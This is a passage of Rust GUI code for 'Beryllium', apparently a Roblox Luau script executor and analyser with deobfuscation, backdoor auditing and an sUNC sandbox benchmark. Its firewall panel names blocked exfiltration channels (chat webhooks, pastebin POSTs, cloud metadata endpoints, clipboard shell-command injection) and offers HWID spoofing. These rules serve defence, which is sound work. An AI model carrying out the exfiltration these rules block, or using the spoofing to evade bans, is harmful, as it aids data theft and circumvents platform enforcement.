                            RichText::new(format!("  • rbxassetid://{id}"))
                                .font(FontId::new(12.0, FontFamily::Monospace))
                                .color(self.theme.term_info),
                        );
                    }
                    ui.add_space(6.0);
                }
                if !rep.captured_remotes.is_empty() {
                    ui.label(
                        RichText::new("Intercepted Network / Remote Calls:")
                            .strong()
                            .color(self.theme.term_warning),
                    );
                    for rem in &rep.captured_remotes {
                        ui.label(
                            RichText::new(format!("  • {rem}"))
                                .font(FontId::new(12.0, FontFamily::Monospace))
                                .color(self.theme.term_info),
                        );
                    }
                    ui.add_space(6.0);
                }
                if !rep.decrypted_strings.is_empty() {
                    ui.label(
                        RichText::new("Decrypted Runtime Strings:")
                            .strong()
                            .color(self.theme.term_success),
                    );
                    for s in &rep.decrypted_strings {
                        ui.label(
                            RichText::new(format!("  • {s:?}"))
                                .font(FontId::new(11.5, FontFamily::Monospace))
                                .color(self.theme.text_muted),
                        );
                    }
                    ui.add_space(8.0);
                }

                ui.label(
                    RichText::new("Audit Findings:")
                        .strong()
                        .color(self.theme.text_primary),
                );
                if rep.findings.is_empty() {
                    ui.label(
                        RichText::new("No backdoor indicators found.")
                            .color(self.theme.term_success),
                    );
                } else {
                    for f in &rep.findings {
                        let col = match f.level {
                            RiskLevel::Critical | RiskLevel::High => self.theme.term_error,
                            RiskLevel::Medium => self.theme.term_warning,
                            RiskLevel::Info => self.theme.term_info,
                        };
                        ui.label(
                            RichText::new(format!(
                                "[{}] L{} {} — {}",
                                f.level.tag(),
                                f.line,
                                f.rule,
                                f.detail
                            ))
                            .font(FontId::new(12.0, FontFamily::Monospace))
                            .color(col),
                        );
                    }
                }
            });
    }

    fn render_unpacked_payloads_body(&self, ui: &mut egui::Ui, salt: &str) {
        ScrollArea::vertical()
            .id_salt(salt)
            .auto_shrink([false, false])
            .show(ui, |ui| {
                let Some(rep) = &self.last_deobf else {
                    ui.label("No unpacked payloads yet.");
                    return;
                };
                if rep.unpacked_payloads.is_empty() {
                    ui.label("No dynamic loadstring() payloads were unpacked.");
                } else {
                    for (i, p) in rep.unpacked_payloads.iter().enumerate() {
                        ui.label(
                            RichText::new(format!("--- Unpacked Payload #{} ---", i + 1))
                                .strong()
                                .color(self.theme.term_warning),
                        );
                        ui.add(
                            egui::Label::new(
                                RichText::new(p)
                                    .font(FontId::new(12.0, FontFamily::Monospace))
                                    .color(self.theme.term_info),
                            )
                            .selectable(true),
                        );
                        ui.add_space(6.0);
                    }
                }
            });
    }

    #[allow(clippy::too_many_lines)]
    fn render_sunc_workspace(&mut self, ui: &mut egui::Ui) {
        let card = Frame::NONE
            .fill(self.theme.glass_elevated)
            .stroke(Stroke::new(1.0, self.theme.specular_border))
            .corner_radius(self.theme.corner_radius)
            .inner_margin(Margin::same(16))
            .show(ui, |ui| {
                ui.set_width(ui.available_width());
                ui.set_height(ui.available_height());

                ui.horizontal(|ui| {
                    ui.label(
                        RichText::new("Isolated mlua Sandbox & sUNC Compliance Benchmark")
                            .strong()
                            .size(16.0)
                            .color(self.theme.text_primary),
                    );
                    ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Play,
                            Some("Re-Run sUNC"),
                            "Execute all 14 sUNC library checks inside the isolated sandbox",
                            true,
                        )
                        .clicked()
                        {
                            self.trigger_sunc();
                        }

                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Trash,
                            Some("Reset VM"),
                            "Clear getgenv(), hooks, and VirtualFS state",
                            false,
                        )
                        .clicked()
                            && !self.worker_busy
                        {
                            self.worker_busy = true;
                            let _ = self.cmd_tx.send(WorkerCmd::ResetSandbox);
                        }

                        theme::liquid_switch(
                            ui,
                            &self.theme,
                            "sunc_fail_only",
                            "Failures Only",
                            &mut self.sunc_only_failures,
                            "Show only failing sUNC checks",
                        );
                    });
                });

                ui.add_space(6.0);

                Frame::NONE
                    .fill(Color32::from_rgba_unmultiplied(12, 13, 17, 225))
                    .stroke(Stroke::new(1.0, self.theme.specular_border))
                    .corner_radius(CornerRadius::same(10))
                    .inner_margin(Margin::same(12))
                    .show(ui, |ui| {
                        ui.set_width(ui.available_width());
                        ui.horizontal(|ui| {
                            ui.label(
                                RichText::new("Read-Only sUNC & Decompiler Sample Script")
                                    .strong()
                                    .size(12.5)
                                    .color(self.theme.text_primary),
                            );
                            ui.label(
                                RichText::new("(non-editable demonstration)")
                                    .size(11.5)
                                    .color(self.theme.text_muted),
                            );
                            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                                if theme::icon_button(
                                    ui,
                                    &self.theme,
                                    VectorIcon::Play,
                                    Some("Run Sample"),
                                    "Execute this read-only sample inside the sUNC sandbox",
                                    true,
                                )
                                .clicked()
                                {
                                    self.trigger_sunc_sample();
                                }
                            });
                        });

                        let sample_job = self.sunc_sample_highlighter.highlight(
                            SUNC_DEMO_SAMPLE,
                            ui.available_width().max(300.0),
                            12.0,
                        );
                        ui.add(egui::Label::new(sample_job).selectable(true));

                        if !self.sunc_sample_logs.is_empty() {
                            ui.separator();
                            for line in &self.sunc_sample_logs {
                                let col = match line.kind {
                                    TermKind::Success => self.theme.term_success,
                                    TermKind::Error => self.theme.term_error,
                                    TermKind::Warning => self.theme.term_warning,
                                    TermKind::InfoPrint => self.theme.term_info,
                                    TermKind::Command => self.theme.text_muted,
                                };
                                ui.label(
                                    RichText::new(&line.text)
                                        .font(FontId::new(11.5, FontFamily::Monospace))
                                        .color(col),
                                );
                            }
                        }
                    });

                ui.add_space(8.0);

                let Some(report) = &self.last_sunc else {
                    ui.label(
                        RichText::new("Running 14-library sUNC verification suite...")
                            .color(self.theme.term_success),
                    );
                    return;
                };

                Frame::NONE
                    .fill(Color32::from_rgba_unmultiplied(10, 12, 14, 215))
                    .stroke(Stroke::new(1.0, self.theme.lime_muted))
                    .corner_radius(CornerRadius::same(10))
                    .inner_margin(Margin::same(12))
                    .show(ui, |ui| {
                        ui.horizontal(|ui| {
                            let score_col = if report.passed == report.total {
                                self.theme.term_success
                            } else {
                                self.theme.term_warning
                            };
                            ui.label(
                                RichText::new(format!("{:.1}% sUNC", report.score_pct))
                                    .strong()
                                    .size(22.0)
                                    .color(score_col),
                            );
                            ui.add_space(12.0);
                            ui.label(
                                RichText::new(format!(
                                    "{}/{} behavioral checks passed in {} ms | 14 Libraries | 64 MB RAM Cap | 500 ms Quota",
                                    report.passed, report.total, report.elapsed_ms
                                ))
                                .font(FontId::new(12.0, FontFamily::Monospace))
                                .color(self.theme.text_primary),
                            );
                        });
                    });

                ui.add_space(8.0);

                ui.horizontal_wrapped(|ui| {
                    for (cat, p, t) in &report.category_stats {
                        let ok = p == t;
                        Frame::NONE
                            .fill(Color32::from_rgba_unmultiplied(15, 18, 22, 200))
                            .stroke(Stroke::new(
                                1.0,
                                if ok {
                                    self.theme.lime_muted
                                } else {
                                    self.theme.term_error
                                },
                            ))
                            .corner_radius(CornerRadius::same(7))
                            .inner_margin(Margin::symmetric(8, 4))
                            .show(ui, |ui| {
                                ui.label(
                                    RichText::new(format!("{cat}: {p}/{t}"))
                                        .font(FontId::new(11.0, FontFamily::Monospace))
                                        .color(if ok {
                                            self.theme.term_success
                                        } else {
                                            self.theme.term_error
                                        }),
                                );
                            });
                    }
                });

                let failed_checks: Vec<_> = report.checks.iter().filter(|c| !c.passed).collect();
                if !failed_checks.is_empty() {
                    ui.add_space(8.0);
                    Frame::NONE
                        .fill(Color32::from_rgba_unmultiplied(36, 16, 18, 205))
                        .stroke(Stroke::new(1.0, self.theme.term_error))
                        .corner_radius(CornerRadius::same(8))
                        .inner_margin(Margin::same(10))
                        .show(ui, |ui| {
                            ui.set_width(ui.available_width());
                            ui.label(
                                RichText::new(format!(
                                    "DEEP FAILURE ANALYSIS ({} failing check{})",
                                    failed_checks.len(),
                                    if failed_checks.len() == 1 { "" } else { "s" }
                                ))
                                .strong()
                                .size(12.0)
                                .color(self.theme.term_error),
                            );
                            for fc in failed_checks {
                                ui.label(
                                    RichText::new(format!(
                                        "• [{} -> {}]\n  Detail: {}",
                                        fc.category, fc.name, fc.detail
                                    ))
                                    .font(FontId::new(11.5, FontFamily::Monospace))
                                    .color(self.theme.term_info),
                                );
                            }
                        });
                }

                ui.separator();

                ScrollArea::vertical()
                    .id_salt("sunc_checks_scroll")
                    .auto_shrink([false, false])
                    .show(ui, |ui| {
                        for chk in &report.checks {
                            if self.sunc_only_failures && chk.passed {
                                continue;
                            }
                            ui.horizontal_wrapped(|ui| {
                                let (badge, col) = if chk.passed {
                                    ("PASS", self.theme.term_success)
                                } else {
                                    ("FAIL", self.theme.term_error)
                                };
                                ui.label(
                                    RichText::new(format!("[{badge}]"))
                                        .strong()
                                        .font(FontId::new(11.5, FontFamily::Monospace))
                                        .color(col),
                                );
                                ui.label(
                                    RichText::new(format!("{:<13}", chk.category))
                                        .font(FontId::new(11.5, FontFamily::Monospace))
                                        .color(self.theme.text_muted),
                                );
                                ui.label(
                                    RichText::new(&chk.name)
                                        .font(FontId::new(12.0, FontFamily::Monospace))
                                        .color(self.theme.term_info),
                                );
                                if !chk.passed {
                                    ui.label(
                                        RichText::new(format!("-> {}", chk.detail))
                                            .font(FontId::new(11.5, FontFamily::Monospace))
                                            .color(self.theme.term_error),
                                    );
                                }
                            });
                        }
                    });
            });

        theme::paint_liquid_glass_chrome(
            ui.painter(),
            card.response.rect,
            self.theme.corner_radius,
            &self.theme,
        );
    }

    #[allow(clippy::too_many_lines)]
    fn render_compiler_workspace(&mut self, ui: &mut egui::Ui) {
        let card = Frame::NONE
            .fill(self.theme.glass_elevated)
            .stroke(Stroke::new(1.0, self.theme.specular_border))
            .corner_radius(self.theme.corner_radius)
            .inner_margin(Margin::same(14))
            .show(ui, |ui| {
                ui.set_width(ui.available_width());
                ui.set_height(ui.available_height());

                ui.horizontal(|ui| {
                    ui.label(
                        RichText::new("Decompiler, Deobfuscator & Bytecode Pipeline")
                            .strong()
                            .size(16.0)
                            .color(self.theme.text_primary),
                    );
                    ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Shield,
                            Some("Deobfuscate & Audit"),
                            "Deep deobfuscate, clone tab as '<name> deobfuscated' & audit",
                            true,
                        )
                        .clicked()
                        {
                            self.trigger_deobfuscate();
                        }

                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Play,
                            Some("Compile & Decomp"),
                            "Compile, compress with LZ4/Zstd, disassemble & decompile",
                            false,
                        )
                        .clicked()
                        {
                            self.trigger_compile_and_decompile();
                        }

                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Code,
                            Some("Minify AST"),
                            "Strip comments/whitespace, fold constants & prune dead branches",
                            false,
                        )
                        .clicked()
                            && !self.worker_busy
                        {
                            self.worker_busy = true;
                            self.compiler_view = CompilerViewMode::MinifiedSource;
                            let _ = self.cmd_tx.send(WorkerCmd::Minify {
                                source: self.active_source(),
                                preserve_lines: true,
                            });
                        }

                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Check,
                            Some("Beautify"),
                            "Format active script cleanly",
                            false,
                        )
                        .clicked()
                            && !self.worker_busy
                        {
                            self.worker_busy = true;
                            let _ = self.cmd_tx.send(WorkerCmd::Beautify(self.active_source()));
                        }

                        theme::liquid_switch(
                            ui,
                            &self.theme,
                            "pre_minify_sw",
                            "Pre-Minify",
                            &mut self.pre_minify,
                            "Strip comments & whitespace before compiling",
                        );
                    });
                });

                ui.add_space(6.0);

                Frame::NONE
                    .fill(Color32::from_rgba_unmultiplied(10, 12, 14, 210))
                    .stroke(Stroke::new(1.0, self.theme.specular_border))
                    .corner_radius(CornerRadius::same(8))
                    .inner_margin(Margin::symmetric(10, 6))
                    .show(ui, |ui| {
                        ui.horizontal_wrapped(|ui| {
                            if let Some(rep) = &self.last_deobf {
                                let v_col = match rep.verdict {
                                    AuditVerdict::Clean => self.theme.term_success,
                                    AuditVerdict::Suspicious => self.theme.term_warning,
                                    AuditVerdict::HighRiskBackdoor => self.theme.term_error,
                                };
                                ui.label(
                                    RichText::new(format!(
                                        "{} (Risk {}/100)",
                                        rep.verdict.label(),
                                        rep.risk_score
                                    ))
                                    .strong()
                                    .font(FontId::new(11.5, FontFamily::Monospace))
                                    .color(v_col),
                                );
                                ui.separator();
                            }
                            let summary = match (&self.last_compile, &self.last_decompile) {
                                (Some(c), Some(d)) => format!(
                                    "LBC v{} | Compile: {} us | Pack: {} us | Decomp: {} us | {} B -> {} B {} ({:.1}%) | Protos: {} | Insns: {}",
                                    c.bytecode_version,
                                    c.compile_micros,
                                    c.compress_micros,
                                    d.elapsed_micros,
                                    c.payload.raw_len,
                                    c.payload.bytes.len(),
                                    c.payload.codec.tag(),
                                    c.payload.ratio_pct(),
                                    d.proto_count,
                                    d.instruction_count
                                ),
                                (Some(c), None) => format!(
                                    "LBC v{} | Compile: {} us | {} B -> {} B {} ({:.1}%) | Lines: {}",
                                    c.bytecode_version,
                                    c.compile_micros,
                                    c.payload.raw_len,
                                    c.payload.bytes.len(),
                                    c.payload.codec.tag(),
                                    c.payload.ratio_pct(),
                                    c.source_metrics.lines
                                ),
                                _ => "Click 'Deobfuscate & Audit' or 'Compile & Decomp' above to inspect everything.".to_owned(),
                            };
                            ui.label(
                                RichText::new(summary)
                                    .font(FontId::new(11.5, FontFamily::Monospace))
                                    .color(self.theme.term_success),
                            );
                        });
                    });

                ui.add_space(6.0);

                ui.horizontal_wrapped(|ui| {
                    let findings_n = self.last_deobf.as_ref().map_or(0, |r| r.findings.len());
                    for (mode, label) in [
                        (CompilerViewMode::Deobfuscated, "Deobfuscated Luau".to_owned()),
                        (
                            CompilerViewMode::BackdoorAudit,
                            format!("Backdoor Audit ({findings_n})"),
                        ),
                        (CompilerViewMode::DecompiledLuau, "Lifted Bytecode".to_owned()),
                        (CompilerViewMode::BytecodeDisasm, "Bytecode Disasm".to_owned()),
                        (CompilerViewMode::MinifiedSource, "Minified Luau".to_owned()),
                    ] {
                        let active = self.compiler_view == mode;
                        if theme::icon_button(ui, &self.theme, VectorIcon::Code, Some(&label), &label, active)
                            .clicked()
                        {
                            self.compiler_view = mode;
                        }
                    }

                    ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Copy,
                            Some("Copy Full"),
                            "Copies full active output to clipboard",
                            false,
                        )
                        .clicked()
                        {
                            let full = self.extract_full_compiler_output();
                            if !full.is_empty() {
                                let len = full.chars().count();
                                ui.ctx().copy_text(full);
                                self.push_term(
                                    TermKind::Success,
                                    format!("[OK] Copied full output ({len} chars) to clipboard."),
                                );
                            }
                        }

                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Folder,
                            Some("Open Tab"),
                            "Open output in a new editor tab",
                            false,
                        )
                        .clicked()
                        {
                            let full = self.extract_full_compiler_output();
                            if !full.is_empty() {
                                let name = match self.compiler_view {
                                    CompilerViewMode::Deobfuscated => "deobfuscated",
                                    CompilerViewMode::BackdoorAudit => "audit_summary.txt",
                                    CompilerViewMode::DecompiledLuau => "decompiled.luau",
                                    CompilerViewMode::BytecodeDisasm => "disasm.lbc",
                                    CompilerViewMode::MinifiedSource => "minified.luau",
                                };
                                self.tabs.push(ScriptTab::new(name, full));
                                self.active_script_tab = self.tabs.len() - 1;
                                self.switch_nav(NavTab::Editor);
                            }
                        }
                    });
                });

                ui.separator();

                match self.compiler_view {
                    CompilerViewMode::Deobfuscated => {
                        let code = self.last_deobf.as_ref().map_or(
                            "-- Click 'Deobfuscate & Audit' to unwrap obfuscation & inspect clean Luau.",
                            |r| r.clean_source.as_str(),
                        );
                        let font_size = self.editor_font_size;
                        ScrollArea::both()
                            .id_salt("comp_deobf_scroll")
                            .auto_shrink([false, false])
                            .show(ui, |ui| {
                                let job = self.deobf_highlighter.highlight(
                                    code,
                                    ui.available_width().max(320.0),
                                    font_size,
                                );
                                ui.add(egui::Label::new(job).selectable(true));
                            });
                    }
                    CompilerViewMode::BackdoorAudit => {
                        self.render_backdoor_report_body(ui, "comp_backdoor_scroll");
                    }
                    CompilerViewMode::DecompiledLuau
                    | CompilerViewMode::BytecodeDisasm
                    | CompilerViewMode::MinifiedSource => {
                        let preview = match self.compiler_view {
                            CompilerViewMode::DecompiledLuau => self.last_decompile.as_ref().map_or(
                                "-- No decompilation output yet.",
                                |d| d.source_preview.as_str(),
                            ),
                            CompilerViewMode::BytecodeDisasm => self.last_decompile.as_ref().map_or(
                                "; No bytecode disassembly yet.",
                                |d| d.disasm_preview.as_str(),
                            ),
                            CompilerViewMode::MinifiedSource => {
                                if self.last_minified_preview.is_empty() {
                                    "-- Click 'Minify AST' above to inspect minified Luau."
                                } else {
                                    self.last_minified_preview.as_str()
                                }
                            }
                            _ => "",
                        };

                        ScrollArea::both()
                            .id_salt("compiler_out_scroll")
                            .auto_shrink([false, false])
                            .show(ui, |ui| {
                                ui.add(
                                    egui::Label::new(
                                        RichText::new(preview)
                                            .font(FontId::new(12.5, FontFamily::Monospace))
                                            .color(self.theme.term_info),
                                    )
                                    .selectable(true),
                                );
                            });
                    }
                }
            });

        theme::paint_liquid_glass_chrome(
            ui.painter(),
            card.response.rect,
            self.theme.corner_radius,
            &self.theme,
        );
    }

    fn extract_full_compiler_output(&mut self) -> String {
        match self.compiler_view {
            CompilerViewMode::Deobfuscated => self
                .last_deobf
                .as_ref()
                .map_or_else(String::new, |r| r.clean_source.clone()),
            CompilerViewMode::BackdoorAudit => {
                self.last_deobf.as_ref().map_or_else(String::new, |r| {
                    let mut s = format!("Verdict: {} ({}/100)\n", r.verdict.label(), r.risk_score);
                    for f in &r.findings {
                        let _ = writeln!(
                            s,
                            "[{}] L{} {} - {}",
                            f.level.tag(),
                            f.line,
                            f.rule,
                            f.detail
                        );
                    }
                    s
                })
            }
            CompilerViewMode::DecompiledLuau => match &self.last_decompile {
                Some(d) => match d.source_payload.decompress_utf8() {
                    Ok(s) => s,
                    Err(e) => {
                        self.push_term(TermKind::Error, format!("[ERR] {e}"));
                        String::new()
                    }
                },
                None => String::new(),
            },
            CompilerViewMode::BytecodeDisasm => match &self.last_decompile {
                Some(d) => match d.disasm_payload.decompress_utf8() {
                    Ok(s) => s,
                    Err(e) => {
                        self.push_term(TermKind::Error, format!("[ERR] {e}"));
                        String::new()
                    }
                },
                None => String::new(),
            },
            CompilerViewMode::MinifiedSource => self.last_minified_preview.clone(),
        }
    }

    fn handle_terminal_command(&mut self, cmd: &str) {
        self.push_term(TermKind::Command, format!("beryllium@workstation:~$ {cmd}"));
        if let Some(url) = cmd.strip_prefix("checkurl ") {
            let trimmed = url.trim();
            if !trimmed.is_empty() && !self.worker_busy {
                self.worker_busy = true;
                let _ = self.cmd_tx.send(WorkerCmd::CheckOutboundUrl {
                    url: trimmed.to_owned(),
                    method: "GET".to_owned(),
                });
            }
            return;
        }
        match cmd {
            "clear" => self.terminal_logs.clear(),
            "help" => self.push_term(
                TermKind::InfoPrint,
                "Commands: help | clear | exec | deobf | sunc | firewall | probe | checkurl <url> | analyze | save | resetvm | compile | decompile | status | version | debug | replay | exit",
            ),
            "exec" | "run" => self.trigger_execute(),
            "deobf" => self.trigger_deobfuscate(),
            "sunc" => {
                self.switch_nav(NavTab::SuncSandbox);
                self.trigger_sunc();
            }
            "firewall" => {
                self.switch_nav(NavTab::KernelFirewall);
                if !self.worker_busy {
                    self.worker_busy = true;
                    let _ = self.cmd_tx.send(WorkerCmd::RunFirewallSelfTest);
                }
            }
            "probe" => {
                self.switch_nav(NavTab::KernelFirewall);
                if !self.worker_busy {
                    self.worker_busy = true;
                    let _ = self.cmd_tx.send(WorkerCmd::ProbeKernel);
                }
            }
            "analyze" => {
                let _ = self.cmd_tx.send(WorkerCmd::AnalyzeSource(self.active_source()));
                self.terminal_dock_tab = TerminalDockTab::StaticAnalysis;
                self.terminal_collapsed = false;
            }
            "save" => self.save_tab_to_disk(self.active_script_tab, true),
            "resetvm" => {
                if !self.worker_busy {
                    self.worker_busy = true;
                    let _ = self.cmd_tx.send(WorkerCmd::ResetSandbox);
                }
            }
            "compile" => self.trigger_compile(),
            "decompile" => {
                self.switch_nav(NavTab::Compiler);
                self.trigger_compile_and_decompile();
            }
            "status" => self.push_term(
                TermKind::Success,
                format!(
                    "[OK] Context={} | Opt=O{} | Tabs={} | Frame={:.1}ms",
                    self.context.label(),
                    self.opt_level,
                    self.tabs.len(),
                    self.frame_ms_smoothed
                ),
            ),
            "version" => self.push_term(
                TermKind::InfoPrint,
                format!(
                    "Beryllium v0.1.0 (GPL-3.0) · sha256:{}",
                    self.self_hash_short
                ),
            ),
            "debug" => {
                self.debug_mode = !self.debug_mode;
                self.push_term(
                    TermKind::InfoPrint,
                    format!(
                        "UI Debug HUD {}",
                        if self.debug_mode { "ON" } else { "OFF" }
                    ),
                );
            }
            "replay" => self.replay_boot_animation(),
            "exit" | "quit" => self.begin_smooth_exit(),
            other => self.push_term(
                TermKind::Warning,
                format!("[WARN] Unknown command '{other}'. Type 'help'."),
            ),
        }
    }

    #[allow(clippy::too_many_lines)]
    fn render_kernel_firewall_workspace(&mut self, ui: &mut egui::Ui) {
        let card = Frame::NONE
            .fill(self.theme.glass_elevated)
            .stroke(Stroke::new(1.0, self.theme.specular_border))
            .corner_radius(self.theme.corner_radius)
            .inner_margin(Margin::same(16))
            .show(ui, |ui| {
                ui.set_width(ui.available_width());
                ui.set_height(ui.available_height());

                ui.horizontal(|ui| {
                    ui.label(
                        RichText::new("OS Kernel Sandbox & Capability Firewall Console")
                            .strong()
                            .size(16.0)
                            .color(self.theme.text_primary),
                    );
                    ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Shield,
                            Some("Run Self-Test"),
                            "Run live Capability Firewall attack-vector self-test on worker thread",
                            true,
                        )
                        .clicked()
                            && !self.worker_busy
                        {
                            self.worker_busy = true;
                            let _ = self.cmd_tx.send(WorkerCmd::RunFirewallSelfTest);
                        }

                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Cpu,
                            Some("Re-Probe Kernel"),
                            "Re-probe native OS kernel isolation layers",
                            false,
                        )
                        .clicked()
                            && !self.worker_busy
                        {
                            self.worker_busy = true;
                            let _ = self.cmd_tx.send(WorkerCmd::ProbeKernel);
                        }

                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Save,
                            Some("Flush VFS Jail"),
                            "Persist in-memory sandbox VFS safely via atomic reparse-checked jail write",
                            false,
                        )
                        .clicked()
                            && !self.worker_busy
                        {
                            self.worker_busy = true;
                            let script_hash = short_sha256_hex(&self.active_source());
                            let _ = self.cmd_tx.send(WorkerCmd::FlushVfsToJail(script_hash));
                        }

                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Trash,
                            Some("Clear Events"),
                            "Clear Capability Firewall event ring buffer",
                            false,
                        )
                        .clicked()
                        {
                            self.firewall.clear_events();
                        }
                    });
                });

                ui.add_space(6.0);

                ScrollArea::vertical()
                    .id_salt("kernel_firewall_scroll")
                    .auto_shrink([false, false])
                    .show(ui, |ui| {
                        // 1. Live Cross-Platform Kernel Isolation Telemetry
                        Frame::NONE
                            .fill(Color32::from_rgba_unmultiplied(10, 12, 15, 220))
                            .stroke(Stroke::new(1.0, self.theme.specular_border))
                            .corner_radius(CornerRadius::same(10))
                            .inner_margin(Margin::same(12))
                            .show(ui, |ui| {
                                ui.set_width(ui.available_width());
                                if let Some(rep) = &self.last_kernel {
                                    let capable = rep.is_fully_capable();
                                    let hdr_col = if capable {
                                        self.theme.term_success
                                    } else if rep
                                        .checks
                                        .iter()
                                        .any(|c| c.status == KernelLayerStatus::Failed)
                                    {
                                        self.theme.term_error
                                    } else {
                                        self.theme.term_warning
                                    };
                                    ui.horizontal_wrapped(|ui| {
                                        ui.label(
                                            RichText::new(format!("Platform: {}", rep.platform))
                                                .strong()
                                                .size(13.0)
                                                .color(self.theme.text_primary),
                                        );
                                        ui.separator();
                                        ui.label(
                                            RichText::new(if capable {
                                                "FULLY CAPABLE"
                                            } else {
                                                "PARTIAL / HOST CONFINED"
                                            })
                                            .strong()
                                            .font(FontId::new(11.5, FontFamily::Monospace))
                                            .color(hdr_col),
                                        );
                                        ui.separator();
                                        ui.label(
                                            RichText::new(format!(
                                                "Profile: {} · {} us",
                                                rep.appcontainer_sid, rep.probe_micros
                                            ))
                                            .font(FontId::new(11.5, FontFamily::Monospace))
                                            .color(self.theme.text_muted),
                                        );
                                    });

                                    if let Some(Err(msg)) = &self.last_kernel_verified {
                                        ui.label(
                                            RichText::new(format!("Verify Note: {msg}"))
                                                .font(FontId::new(11.0, FontFamily::Monospace))
                                                .color(self.theme.term_warning),
                                        );
                                    }

                                    ui.add_space(6.0);
                                    ui.horizontal_wrapped(|ui| {
                                        for (label, ok) in [
                                            ("Zero Child Processes", rep.zero_child_processes),
                                            ("Zero Network Caps", rep.zero_network_capabilities),
                                            ("Kill On Close", rep.kill_on_job_close),
                                            ("Low Integrity / LSM", rep.low_integrity_token),
                                        ] {
                                            let col = if ok {
                                                self.theme.term_success
                                            } else {
                                                self.theme.term_warning
                                            };
                                            Frame::NONE
                                                .fill(Color32::from_rgba_unmultiplied(16, 19, 24, 210))
                                                .stroke(Stroke::new(1.0, col))
                                                .corner_radius(CornerRadius::same(6))
                                                .inner_margin(Margin::symmetric(8, 3))
                                                .show(ui, |ui| {
                                                    ui.label(
                                                        RichText::new(format!(
                                                            "{label}: {}",
                                                            if ok { "YES" } else { "NO" }
                                                        ))
                                                        .font(FontId::new(11.0, FontFamily::Monospace))
                                                        .color(col),
                                                    );
                                                });
                                        }
                                    });

                                    ui.add_space(8.0);
                                    for chk in &rep.checks {
                                        let col = match chk.status {
                                            KernelLayerStatus::Enforced => self.theme.term_success,
                                            KernelLayerStatus::SupportedUnavailable => {
                                                self.theme.term_warning
                                            }
                                            KernelLayerStatus::Failed => self.theme.term_error,
                                        };
                                        ui.horizontal_wrapped(|ui| {
                                            ui.label(
                                                RichText::new(format!("[{}]", chk.status.tag()))
                                                    .strong()
                                                    .font(FontId::new(11.5, FontFamily::Monospace))
                                                    .color(col),
                                            );
                                            ui.label(
                                                RichText::new(chk.name)
                                                    .strong()
                                                    .font(FontId::new(12.0, FontFamily::Monospace))
                                                    .color(self.theme.text_primary),
                                            );
                                            ui.label(
                                                RichText::new(&chk.detail)
                                                    .font(FontId::new(11.5, FontFamily::Monospace))
                                                    .color(self.theme.text_muted),
                                            );
                                        });
                                    }
                                } else {
                                    ui.label(
                                        RichText::new("Probing native OS kernel isolation...")
                                            .color(self.theme.term_info),
                                    );
                                }
                            });

                        ui.add_space(8.0);

                        // 2. Live Capability Firewall Policy Controls & DNS/URL SSRF Probe
                        let snap = self.firewall.policy_snapshot();
                        let mut block_webhooks = snap.block_webhooks;
                        let mut block_lan = snap.block_lan_and_loopback;
                        let mut block_pastebins = snap.block_pastebins_on_post;
                        let mut guard_robux = snap.guard_robux_prompts;
                        let mut guard_clip = snap.guard_clipboard_hijack;
                        let mut spoof_hwid = snap.spoof_hwid;

                        Frame::NONE
                            .fill(Color32::from_rgba_unmultiplied(12, 14, 18, 220))
                            .stroke(Stroke::new(1.0, self.theme.specular_border))
                            .corner_radius(CornerRadius::same(10))
                            .inner_margin(Margin::same(12))
                            .show(ui, |ui| {
                                ui.set_width(ui.available_width());
                                ui.label(
                                    RichText::new(format!(
                                        "Capability Firewall Policy  (Jail Root: {} · Quota: {} MiB · Max Files: {})",
                                        snap.workspace_root.display(),
                                        snap.per_script_quota_bytes / (1024 * 1024),
                                        snap.max_files_per_script
                                    ))
                                    .strong()
                                    .size(12.5)
                                    .color(self.theme.text_primary),
                                );
                                ui.add_space(6.0);

                                let mut changed = false;
                                ui.horizontal_wrapped(|ui| {
                                    changed |= theme::liquid_switch(
                                        ui,
                                        &self.theme,
                                        "fw_webhooks",
                                        "Block Webhooks",
                                        &mut block_webhooks,
                                        "Block Discord, Slack, Telegram & webhook exfiltration sinks",
                                    );
                                    changed |= theme::liquid_switch(
                                        ui,
                                        &self.theme,
                                        "fw_lan",
                                        "Block LAN/IMDS SSRF",
                                        &mut block_lan,
                                        "Block loopback, RFC1918, CGNAT, and cloud metadata endpoints",
                                    );
                                    changed |= theme::liquid_switch(
                                        ui,
                                        &self.theme,
                                        "fw_pastebin",
                                        "Block Pastebin POST",
                                        &mut block_pastebins,
                                        "Block POST/PUT/PATCH requests to pastebin hosts",
                                    );
                                    changed |= theme::liquid_switch(
                                        ui,
                                        &self.theme,
                                        "fw_robux",
                                        "Robux Prompt Guard",
                                        &mut guard_robux,
                                        "Block unauthorized MarketplaceService purchase prompts",
                                    );
                                    changed |= theme::liquid_switch(
                                        ui,
                                        &self.theme,
                                        "fw_clip",
                                        "Clipboard Guard",
                                        &mut guard_clip,
                                        "Block shell commands, ANSI escapes, and paste-jack newlines",
                                    );
                                    changed |= theme::liquid_switch(
                                        ui,
                                        &self.theme,
                                        "fw_hwid",
                                        "Spoof HWID",
                                        &mut spoof_hwid,
                                        "Return session-salted per-script virtual HWIDs",
                                    );
                                });

                                if changed {
                                    self.firewall.update_policy(|p| {
                                        p.block_webhooks = block_webhooks;
                                        p.block_lan_and_loopback = block_lan;
                                        p.block_pastebins_on_post = block_pastebins;
                                        p.guard_robux_prompts = guard_robux;
                                        p.guard_clipboard_hijack = guard_clip;
                                        p.spoof_hwid = spoof_hwid;
                                    });
                                }

                                ui.add_space(8.0);
                                ui.horizontal(|ui| {
                                    ui.label("Allowlist Host:");
                                    ui.add(
                                        TextEdit::singleline(&mut self.fw_allowlist_input)
